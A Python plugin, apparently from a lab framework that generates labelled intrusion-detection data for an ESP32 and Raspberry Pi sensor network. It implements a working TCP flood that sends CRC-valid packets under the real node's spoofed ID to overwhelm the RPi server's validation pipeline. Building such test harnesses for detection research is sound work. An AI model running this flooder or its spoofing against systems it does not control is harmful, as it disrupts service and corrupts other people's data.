"""
=============================================================================
 flood.py
 TCP Flooding / Denial-of-Service Attack plugin.
=============================================================================
 Sends a high volume of legitimate-format binary packets to the RPi TCP
 server using a raw Python socket (no Scapy required for sending).

 Impact on cyber features:
   - total_packets         ↑↑ dramatically
   - packet_rate           ↑↑ (e.g. 200 pkt/s vs normal ~0.5 pkt/s)
   - data_rate             ↑↑
   - burst_intensity       ↑ (uniform high-rate = high burst intensity)
   - mean_interarrival_time ↓ (very short gaps between packets)
   - std_interarrival_time  ↓ (very consistent rapid arrivals)
   - duplicate_packet_count ↑ (seq numbers wrap/repeat fast)
   - out_of_order_count    ↑

 Label written: "FloodAttack"
=============================================================================
"""
import socket
import struct
import threading
import time

from core.base_attack import Attack


# ---------------------------------------------------------------------------
# Packet builder — identical layout to the real ESP32 firmware (126 bytes)
# ---------------------------------------------------------------------------
#
#  Offset  Size  Field
#  0       2     Magic (0xABCD little-endian)
#  2       1     Version (1)
#  3       1     Node ID
#  4       4     Sequence number (uint32)
#  8       8     Timestamp ms (uint64)
#  16      12    Mean X/Y/Z (3× float32)
#  28      12    RMS  X/Y/Z
#  40      12    Std  X/Y/Z
#  52      12    Max  X/Y/Z
#  64      12    Min  X/Y/Z
#  76      12    P2P  X/Y/Z
#  88      12    Skew X/Y/Z
# 100      12    Kurt X/Y/Z
# 112      12    Crest X/Y/Z
# 124      2     CRC16-CCITT
#  Total: 126 bytes

_PACKET_FMT = "<HBBIQfffffffffffffffffffffffffff"
_PACKET_SIZE_NO_CRC = struct.calcsize(_PACKET_FMT)  # 124 bytes


def _crc16_ccitt(data: bytes) -> int:
    """CRC-16/CCITT-FALSE — matches the ESP32 CRCManager."""
    crc = 0xFFFF
    for byte in data:
        crc ^= byte << 8
        for _ in range(8):
            if crc & 0x8000:
                crc = (crc << 1) ^ 0x1021
            else:
                crc <<= 1
            crc &= 0xFFFF
    return crc


def _build_flood_packet(seq: int, node_id: int = 1, ts_ms: int = 0) -> bytes:
    """Build a syntactically valid 126-byte packet with all-zero features."""
    body = struct.pack(
        _PACKET_FMT,
        0xABCD,    # magic
        1,         # version
        node_id,   # node_id
        seq,       # sequence number
        ts_ms,     # timestamp ms
        # 27 floats: mean/rms/std/max/min/p2p/skew/kurt/crest × XYZ
        *([0.0] * 27),
    )
    crc = _crc16_ccitt(body)
    return body + struct.pack("<H", crc)


# ---------------------------------------------------------------------------

class FloodAttack(Attack):
    """
    TCP Flood / DoS attack against the RPi edge node.

    Opens a persistent TCP connection to the RPi server and blasts
    high-rate valid-format packets to overwhelm the validation pipeline.
    """

    def execute(self) -> None:
        cfg             = self.config_manager.get("flood", {})
        pps             = cfg.get("packets_per_second", 200)
        duration_sec    = cfg.get("duration_sec", 60)
        server_ip       = self.config_manager.get("server_ip", "127.0.0.1")
        server_port     = self.config_manager.get("server_port", 9000)
        node_id         = cfg.get("fake_node_id", 1)  # same node_id as real ESP32 to pollute its window

        self.logger.info("=" * 60)
        self.logger.info(f"FLOOD ATTACK — {pps} pkt/s for {duration_sec}s → {server_ip}:{server_port}")
        self.logger.info("=" * 60)

        self._write_label("FloodAttack")
        try:
            self._run_flood(server_ip, server_port, pps, duration_sec, node_id)
            self.logger.info("FLOOD ATTACK — Finished ✓")
        finally:
            self._clear_label()
            self.logger.info("[Label IPC] Label restored to 'Normal'")

    # ------------------------------------------------------------------

    def _run_flood(self, ip: str, port: int, pps: int, duration: float, node_id: int) -> None:
        interval_sec  = 1.0 / pps
        deadline      = time.time() + duration
        seq           = 0
        sent          = 0
        errors        = 0
        sock          = None

        def _connect():
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(5.0)
            s.connect((ip, port))
            s.settimeout(None)
            return s

        try:
            sock = _connect()
            self.logger.info(f"Flood socket connected to {ip}:{port}")
        except Exception as e:
            self.logger.error(f"Cannot connect to {ip}:{port} — {e}")
            return

        last_log = time.time()

        while time.time() < deadline:
            pkt = _build_flood_packet(seq % 0xFFFFFFFF, node_id=node_id,
                                      ts_ms=int(time.time() * 1000))
            try:
                sock.sendall(pkt)
                # Drain any ACK byte without blocking
                sock.setblocking(False)
                try:
                    sock.recv(1)
                except BlockingIOError:
                    pass
                sock.setblocking(True)
                sent += 1
                seq  += 1
            except Exception as e:
                errors += 1
                self.logger.warning(f"Flood send error (reconnecting): {e}")
                try:
                    sock.close()
                    sock = _connect()
                except Exception as ce:
                    self.logger.error(f"Reconnect failed: {ce}")
                    break

            # Rate control
            time.sleep(interval_sec)

            # Progress log every 10 seconds
            if time.time() - last_log >= 10:
                elapsed = duration - (deadline - time.time())
                self.logger.info(
                    f"  [Flood] {sent} packets sent | {errors} errors | "
                    f"{elapsed:.0f}/{duration}s elapsed"
                )
                last_log = time.time()

        if sock:
            sock.close()

        self.logger.info(f"Flood complete: {sent} packets sent, {errors} errors.")
